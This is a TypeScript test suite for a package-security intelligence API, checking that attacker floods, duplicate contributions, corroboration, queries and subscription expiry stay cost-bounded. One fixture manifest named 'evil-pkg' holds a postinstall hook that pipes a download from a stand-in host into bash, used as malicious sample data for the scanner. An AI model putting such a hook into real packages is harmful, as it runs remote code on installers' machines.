/* eslint-disable @typescript-eslint/no-explicit-any */
/**
 * Sentinel: Intelligence API adversarial-economics battery (Cloud side).
 *
 * Batteries #1 (authorization) and #2 (trust) proved the attacker cannot get
 * in and cannot fabricate authority. THIS battery asks the enterprise question:
 *
 *     "Can an attacker make Sentinel spend much more than they pay for?"
 *
 * Every test measures a COST PROPERTY and asserts it is linear/bounded, never
 * superlinear:
 *
 *   contribution  — one accepted contribution writes a constant number of rows
 *                   (≈1 canonical + 1 evidence + telemetry): the ratio is 1:1.
 *                   A contribution to content X never touches content Y (zero
 *                   fan-out — no cross-content re-analysis, no extra history).
 *   pool growth   — a per-content flood is capped by the eviction bound
 *                   (MAX_OBSERVATIONS_PER_CONTENT) and the canonical record is
 *                   never duplicated; duplicates/replays cost the attacker a
 *                   request but cost Sentinel ~nothing (rejected before writes,
 *                   no usage increment).
 *   corroboration — the amplification factor is exactly MIN_CORROBORATION (2)
 *                   distinct identities and NO MORE: after corroboration,
 *                   additional witnesses add ZERO canonical history/weight
 *                   (the ladder is capped, not compounding).
 *   query         — the one genuine amplification surface: NO route-level
 *                   limiter (only the middleware IP limiter caps volume). The
 *                   per-request cost stays O(1) single-record regardless of
 *                   pool size, so the lever is pure volume.
 *   ceilings      — per-identity spend is hard-capped by rate (10/min) and the
 *                   monthly quota; K identities scale LINEARLY (K× budget,
 *                   K× rows) — never superlinear.
 *   races         — concurrent corroboration serializes to one canonical record
 *                   that is never verified:true; a flood after revocation
 *                   cannot regrow the pool or resurrect the verdict.
 *   outage        — the request-time D1 gate is the fail-closed backstop even
 *                   when the reconciliation cron is fail-open during a PayPal
 *                   outage: expired non-PayPal profiles are cut off at request
 *                   time, PayPal-tracked profiles are not prematurely cut off.
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import crypto from 'crypto';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken } from '../../lib/auth/api-tokens';
import { setPhase, currentMonth } from '../../lib/db';
import {
  revokeContentIntel,
  lookupContentIntel,
  clearContentIntelCache,
  CONTENT_INTEL_SCANNER_VERSION,
} from '../../lib/scanner/content_intel';
import { queryContentIntel } from '../../lib/scanner/content_intel_query';
import {
  clearEvidencePool,
  getEvidenceObservations,
} from '../../lib/scanner/content_intel_evidence';
import {
  applyContribution,
  deriveContentIdFromManifest,
} from '../../lib/scanner/content_intel_contribution';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';
import {
  clearContentIntelLookupTelemetry,
  getContentIntelLookupSnapshot,
} from '../../lib/scanner/content_intel_lookup_telemetry';
import {
  clearContentIntelContributionTelemetry,
} from '../../lib/scanner/content_intel_contribution_telemetry';
import { POST as matchPOST } from '../../app/api/intelligence/match/route';
import { resetMatchRateLimit } from '../../lib/scanner/content-intel-match-rate-limit';
import { POST as queryPOST } from '../../app/api/intelligence/query/route';
import { POST as contributePOST } from '../../app/api/intelligence/contribute/route';
import { resetContributeRateLimit, CONTRIBUTE_RATE_LIMIT_PER_MIN } from '../../lib/scanner/content-intel-contribute-rate-limit';

const KEY_HEX = 'e'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-intel-economics.db');

// MAX_OBSERVATIONS_PER_CONTENT lives in content_intel_evidence.ts (not exported);
// the invariant under test is "bounded", so the test asserts the observed cap.
const OBSERVATIONS_CAP = 256;
const ENTERPRISE_QUOTA = 100000;

const trustMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
}));

vi.mock('@/lib/plan-gate', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@/lib/plan-gate')>();
  return { ...actual, getAuthUser: trustMocks.getAuthUser };
});

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

vi.mock('@/lib/admin', () => ({
  getSupabaseAdmin: vi.fn(),
  isAdmin: () => false,
}));

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS intel_lookup_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_contributions (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_evidence (
      content_id TEXT NOT NULL,
      evidence_fingerprint TEXT NOT NULL,
      state TEXT NOT NULL,
      risk TEXT NOT NULL,
      scanner_version TEXT NOT NULL,
      contributor_hash TEXT NOT NULL,
      first_seen_at INTEGER NOT NULL,
      count INTEGER NOT NULL DEFAULT 1,
      evidence_json TEXT NOT NULL,
      signals_json TEXT,
      ecosystem TEXT,
      package_name TEXT,
      package_version TEXT,
      package_hash TEXT,
      package_identity TEXT,
      package_identity_hash TEXT,
      PRIMARY KEY (content_id, evidence_fingerprint, state)
    );
    CREATE TABLE IF NOT EXISTS profiles (
      id TEXT PRIMARY KEY,
      tier TEXT DEFAULT 'FREE',
      paypal_subscription_id TEXT,
      subscription_start TEXT,
      subscription_end TEXT,
      scheduled_tier TEXT,
      created_at TEXT,
      updated_at TEXT
    );
  `);
  return testDb;
}

function sriFromText(text: string): string {
  return `sha512-${crypto.createHash('sha512').update(text).digest('base64')}`;
}

function contributionBody(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  const manifest = JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function evilEvidenceBody(message = 'preinstall') {
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message },
  ];
  return { risk: 'critical' as const, manifestHash: reputationManifestHash(alerts, []), alerts, deltas: [] };
}

function makeRequest(url: string, body: unknown, bearer?: string, session = false): NextRequest {
  return new NextRequest(`http://localhost${url}`, {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: {
      ...(bearer ? { authorization: `Bearer ${bearer}` } : {}),
      ...(session ? { cookie: 'sb-session=fake' } : {}),
    },
  });
}

function countRows(table: string): number {
  return (db.prepare(`SELECT COUNT(*) as c FROM ${table}`).get() as { c: number }).c;
}

function countEvidenceRows(contentId: string): number {
  return (db.prepare('SELECT COUNT(*) as c FROM content_intel_evidence WHERE content_id = ?').get(contentId) as { c: number }).c;
}

function usageRow(subjectId: string): { scansCount: number; apiCalls: number } | undefined {
  return db
    .prepare('SELECT scans_count as scansCount, api_calls as apiCalls FROM usage_logs WHERE user_id = ? AND month = ?')
    .get(subjectId, currentMonth()) as { scansCount: number; apiCalls: number } | undefined;
}

function seedProfile(
  subjectId: string,
  over: { tier?: string; subscriptionEnd?: string | null; paypalSubscriptionId?: string | null } = {},
): void {
  const row = {
    tier: over.tier ?? 'ENTERPRISE',
    subscription_end: over.subscriptionEnd === undefined ? null : over.subscriptionEnd,
    paypal_subscription_id: over.paypalSubscriptionId === undefined ? null : over.paypalSubscriptionId,
  };
  const now = new Date().toISOString();
  db.prepare(
    `INSERT INTO profiles (id, tier, paypal_subscription_id, subscription_end, created_at, updated_at)
     VALUES (?, ?, ?, ?, ?, ?)
     ON CONFLICT(id) DO UPDATE SET
       tier = excluded.tier,
       paypal_subscription_id = excluded.paypal_subscription_id,
       subscription_end = excluded.subscription_end,
       updated_at = excluded.updated_at`,
  ).run(subjectId, row.tier, row.paypal_subscription_id, row.subscription_end, now, now);
}

describe('POST /api/intelligence/* (adversarial-economics battery)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    setPhase('profiles', 'sqlite');
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
    clearContentIntelLookupTelemetry();
    clearContentIntelContributionTelemetry();
    resetMatchRateLimit();
    resetContributeRateLimit();
    trustMocks.getAuthUser.mockReset().mockResolvedValue(null);
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    setPhase('profiles', 'dual');
    setPhase('usage_logs', 'dual');
    setPhase('daily_scan_logs', 'dual');
    vi.unstubAllEnvs();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      clearContentIntelLookupTelemetry();
    } catch {
      /* ignore */
    }
    try {
      clearContentIntelContributionTelemetry();
    } catch {
      /* ignore */
    }
    resetMatchRateLimit();
    resetContributeRateLimit();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  async function token(subjectId = 'paid-user'): Promise<string> {
    seedProfile(subjectId);
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  // ── 1. Contribution cost: linear, zero fan-out ────────────────────────────

  it('contribution cost is linear: N distinct contents → N canonical + N evidence rows (1:1 ratio)', async () => {
    const t = await await token('economist');
    for (let i = 0; i < 5; i++) {
      const manifest = `{ "name": "linear-${i}", "version": "1.0.0", "scripts": {} }`;
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', contributionBody({ manifest, contentId: deriveContentIdFromManifest(manifest)! }), t),
      );
      expect(res.status).toBe(200);
    }
    expect(countRows('content_intel')).toBe(5);
    expect(countRows('content_intel_evidence')).toBe(5);
    expect(usageRow('economist')?.apiCalls).toBe(5);
  });

  it('a contribution to content X does NOT touch content Y (zero fan-out, no cross-content writes)', async () => {
    const t = await await token('zo');
    const yManifest = `{ "name": "victim", "version": "1.0.0", "scripts": {} }`;
    const yBody = contributionBody({ manifest: yManifest, contentId: deriveContentIdFromManifest(yManifest)! });
    await contributePOST(makeRequest('/api/intelligence/contribute', yBody, t));
    const yBefore = JSON.stringify(lookupContentIntel(yBody.contentId as string)!);
    const yObsBefore = getEvidenceObservations(yBody.contentId as string).length;

    const xManifest = `{ "name": "attacker-x", "version": "1.0.0", "scripts": {} }`;
    const xBody = contributionBody({ manifest: xManifest, contentId: deriveContentIdFromManifest(xManifest)! });
    await contributePOST(makeRequest('/api/intelligence/contribute', xBody, t));

    expect(JSON.stringify(lookupContentIntel(yBody.contentId as string)!)).toBe(yBefore);
    expect(getEvidenceObservations(yBody.contentId as string).length).toBe(yObsBefore);
  });

  // ── 2. Pool / DB growth bounds ────────────────────────────────────────────

  it('flooding ONE contentId with distinct evidence is capped at the observation bound (eviction works)', () => {
    const manifest = JSON.stringify({ name: 'flood', version: '1.0.0', scripts: {} });
    const contentId = deriveContentIdFromManifest(manifest)!;
    for (let i = 0; i < 300; i++) {
      applyContribution(
        { contentId, manifest, state: 'MALICIOUS', scannerVersion: CONTENT_INTEL_SCANNER_VERSION, evidence: evilEvidenceBody('f' + i) },
        { subjectId: 'flooder-' + i },
      );
    }
    const obs = getEvidenceObservations(contentId);
    expect(obs.length).toBeLessThanOrEqual(OBSERVATIONS_CAP);
    expect(obs.length).toBeLessThan(300); // eviction actually ran
    expect(obs.length).toBeGreaterThan(0);
    expect(countEvidenceRows(contentId)).toBe(obs.length);
    expect(countRows('content_intel')).toBe(1); // one canonical, never duplicated
  });

  it('duplicate/replay floods are cheap: identical evidence → one row, one usage increment', async () => {
    const t = await await token('dupe');
    const body = contributionBody();
    for (let i = 0; i < 10; i++) {
      const res = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
      expect(res.status).toBe(200);
    }
    expect(countEvidenceRows(body.contentId as string)).toBe(1);
    expect(countRows('content_intel')).toBe(1);
    expect(usageRow('dupe')?.apiCalls).toBe(1);
  });

  // ── 3. Corroboration economics: cost floor, capped ceiling ────────────────

  it('escalating a signal costs exactly MIN_CORROBORATION (2) distinct identities — one is never enough', async () => {
    const safeManifest = JSON.stringify({ name: 'floor', version: '1.0.0', scripts: {} });
    const contentId = deriveContentIdFromManifest(safeManifest)!;
    const seed = contributionBody({
      state: 'KNOWN_SAFE',
      manifest: safeManifest,
      contentId,
      evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
    });
    await contributePOST(makeRequest('/api/intelligence/contribute', seed, await token('seed-1')));

    const attack = contributionBody({ contentId, manifest: safeManifest });
    const first = await contributePOST(makeRequest('/api/intelligence/contribute', attack, await token('att-1')));
    expect((await first.json()) as any).toMatchObject({ applied: false, reason: 'pending-corroboration' });
    expect(queryContentIntel(contentId).state).toBe('KNOWN_SAFE');

    const second = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...attack, evidence: evilEvidenceBody('witness-2') }, await token('att-2')),
    );
    expect((await second.json()) as any).toMatchObject({ applied: true, state: 'MALICIOUS' });
    expect(queryContentIntel(contentId).state).toBe('MALICIOUS');
  });

  it('the corroboration ceiling does not compound: extra witnesses add ZERO canonical history/weight', async () => {
    const safeManifest = JSON.stringify({ name: 'nocap', version: '1.0.0', scripts: {} });
    const contentId = deriveContentIdFromManifest(safeManifest)!;
    const seed = contributionBody({
      state: 'KNOWN_SAFE',
      manifest: safeManifest,
      contentId,
      evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
    });
    await contributePOST(makeRequest('/api/intelligence/contribute', seed, await token('seed-1')));

    const attack = contributionBody({ contentId, manifest: safeManifest });
    const tokens = await Promise.all(
      ['m-1', 'm-2', 'm-3', 'm-4', 'm-5', 'm-6', 'm-7', 'm-8', 'm-9', 'm-10'].map((s) => token(s)),
    );
    for (let i = 0; i < 10; i++) {
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', { ...attack, evidence: evilEvidenceBody('m' + i) }, tokens[i]),
      );
      expect(res.status).toBe(200);
    }

    const rec = lookupContentIntel(contentId)!;
    expect(rec.state).toBe('MALICIOUS');
    expect(rec.verified).toBe(false);
    // first_analysis (seed) + corroborated (upgrade) = exactly 2 events; the 8
    // reaffirm witnesses after corroboration added nothing to the canonical.
    expect(rec.revalidationHistory.length).toBe(2);
    expect(rec.revalidationHistory.filter((e) => e.trigger === 'corroborated').length).toBe(1);

    const victim = await await token('victim');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId }, victim));
    const json = await match.json();
    expect(json.state).toBe('MALICIOUS');
    // 10 MALICIOUS witnesses + the KNOWN_SAFE seed observer = 11 distinct in the pool.
    expect(json.match.sharedEvidence.distinctContributors).toBe(11);
    expect(json.contentIdLevel.verified).toBe(false);
  });

  // ── 4. Query amplification (the one real surface) ─────────────────────────

  it('query has NO route-level limiter and stays O(1): 40 queries succeed, telemetry counts 40, no pool enumeration', async () => {
    const t = await await token('builder');
    for (let i = 0; i < 5; i++) {
      const manifest = `{ "name": "pool-${i}", "version": "1.0.0", "scripts": {} }`;
      await contributePOST(
        makeRequest('/api/intelligence/contribute', contributionBody({ manifest, contentId: deriveContentIdFromManifest(manifest)! }), t),
      );
    }

    const reader = await await token('reader');
    for (let i = 0; i < 40; i++) {
      const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('q-' + i) }, reader));
      expect(res.status).toBe(200);
    }
    expect(getContentIntelLookupSnapshot(30).queries).toBe(40);

    const fresh = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('fresh') }, reader));
    const json = await fresh.json();
    expect(Array.isArray(json)).toBe(false);
    expect(json.found).toBe(false);
    expect(JSON.stringify(json)).not.toContain('pool-');
  });

  // ── 5. Per-identity spend ceilings ────────────────────────────────────────

  it('a single identity has a hard spend ceiling: rate (10/min) and monthly quota halt writes', async () => {
    const t = await await token('ceiling');
    for (let i = 0; i < CONTRIBUTE_RATE_LIMIT_PER_MIN; i++) {
      const manifest = `{ "name": "c-${i}", "version": "1.0.0", "scripts": {} }`;
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', contributionBody({ manifest, contentId: deriveContentIdFromManifest(manifest)! }), t),
      );
      expect(res.status).toBe(200);
    }
    const rateBlocked = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t));
    expect(rateBlocked.status).toBe(429);

    // Quota ceiling: at the monthly cap, writes halt and NO new rows appear.
    resetContributeRateLimit();
    db.prepare('UPDATE usage_logs SET api_calls = ? WHERE user_id = ? AND month = ?')
      .run(ENTERPRISE_QUOTA, 'ceiling', currentMonth());
    const rowsBefore = countRows('content_intel_evidence');
    const freshManifest = `{ "name": "quota-ceiling", "version": "1.0.0", "scripts": {} }`;
    const quotaRes = await contributePOST(
      makeRequest('/api/intelligence/contribute', contributionBody({ manifest: freshManifest, contentId: deriveContentIdFromManifest(freshManifest)! }), t),
    );
    expect(quotaRes.status).toBe(429);
    expect(countRows('content_intel_evidence')).toBe(rowsBefore);
  });

  it('K identities scale linearly: K× budget yields K× rows — never superlinear', async () => {
    for (let k = 0; k < 3; k++) {
      const t = await await token('acct-' + k);
      for (let i = 0; i < 3; i++) {
        const manifest = `{ "name": "lin-${k}-${i}", "version": "1.0.0", "scripts": {} }`;
        const res = await contributePOST(
          makeRequest('/api/intelligence/contribute', contributionBody({ manifest, contentId: deriveContentIdFromManifest(manifest)! }), t),
        );
        expect(res.status).toBe(200);
      }
    }
    expect(countRows('content_intel_evidence')).toBe(9);
    expect(countRows('content_intel')).toBe(9);
    for (let k = 0; k < 3; k++) {
      expect(usageRow('acct-' + k)?.apiCalls).toBe(3);
    }
  });

  // ── 6. Races ──────────────────────────────────────────────────────────────

  it('concurrent corroboration witnesses serialize safely: one canonical, corroborated, never verified:true', async () => {
    const safeManifest = JSON.stringify({ name: 'race', version: '1.0.0', scripts: {} });
    const contentId = deriveContentIdFromManifest(safeManifest)!;
    const seed = contributionBody({
      state: 'KNOWN_SAFE',
      manifest: safeManifest,
      contentId,
      evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
    });
    await contributePOST(makeRequest('/api/intelligence/contribute', seed, await token('seed-1')));

    const attack = contributionBody({ contentId, manifest: safeManifest });
    const results = await Promise.all([
      contributePOST(makeRequest('/api/intelligence/contribute', { ...attack, evidence: evilEvidenceBody('race-a') }, await token('race-a'))),
      contributePOST(makeRequest('/api/intelligence/contribute', { ...attack, evidence: evilEvidenceBody('race-b') }, await token('race-b'))),
    ]);
    for (const r of results) expect(r.status).toBe(200);

    const rows = db.prepare('SELECT COUNT(*) as c FROM content_intel WHERE content_id = ?').get(contentId) as { c: number };
    expect(rows.c).toBe(1);
    const q = queryContentIntel(contentId);
    expect(q.state).toBe('MALICIOUS');
    expect(q.verified).toBe(false);
    expect(getEvidenceObservations(contentId).filter((o) => o.state === 'MALICIOUS').length).toBe(2);
  });

  it('after revocation, a flood of NEW distinct evidence cannot regrow the pool or resurrect the verdict', async () => {
    const manifest = JSON.stringify({ name: 'rev', version: '1.0.0', scripts: {} });
    const contentId = deriveContentIdFromManifest(manifest)!;
    const body = contributionBody({ contentId, manifest });
    await contributePOST(makeRequest('/api/intelligence/contribute', body, await token('first')));
    expect(getEvidenceObservations(contentId)).toHaveLength(1);

    revokeContentIntel(contentId);

    const postRevokeTokens = await Promise.all(
      Array.from({ length: 5 }, (_, i) => token('post-' + i)),
    );
    const results = await Promise.all(
      postRevokeTokens.map((t, i) =>
        contributePOST(
          makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('post-revoke-' + i) }, t),
        ),
      ),
    );
    for (const r of results) {
      expect((await r.json()) as any).toMatchObject({ applied: false, reason: 'revoked-content' });
    }
    expect(lookupContentIntel(contentId)?.state).toBe('REVOKED');
    expect(getEvidenceObservations(contentId)).toHaveLength(1);
  });

  // ── 7. PayPal outage + entitlement expiry (fail-open cron vs fail-closed gate) ──

  it('during a PayPal outage (cron fail-open), the request-time D1 gate still enforces expiry for non-PayPal profiles', async () => {
    // Reconciliation cron during outage: getPayPalSubscriptionStatus throws →
    // unchecked++, NO downgrade (route.ts:142-154). The gate must not rely on it.
    seedProfile('paypal-outage', {
      subscriptionEnd: new Date(Date.now() - 3_600_000).toISOString(),
      paypalSubscriptionId: 'I-OUTAGE',
    });
    trustMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'paypal-outage' });
    const paypalKeep = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('po') }, undefined, true));
    expect(paypalKeep.status).toBe(200); // PayPal authority: no premature cut-off

    seedProfile('no-paypal-expired', { subscriptionEnd: new Date(Date.now() - 3_600_000).toISOString() });
    trustMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'no-paypal-expired' });
    const cutOff = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('po2') }, undefined, true));
    expect(cutOff.status).toBe(403); // D1 request-time backstop, independent of the cron
  });
});
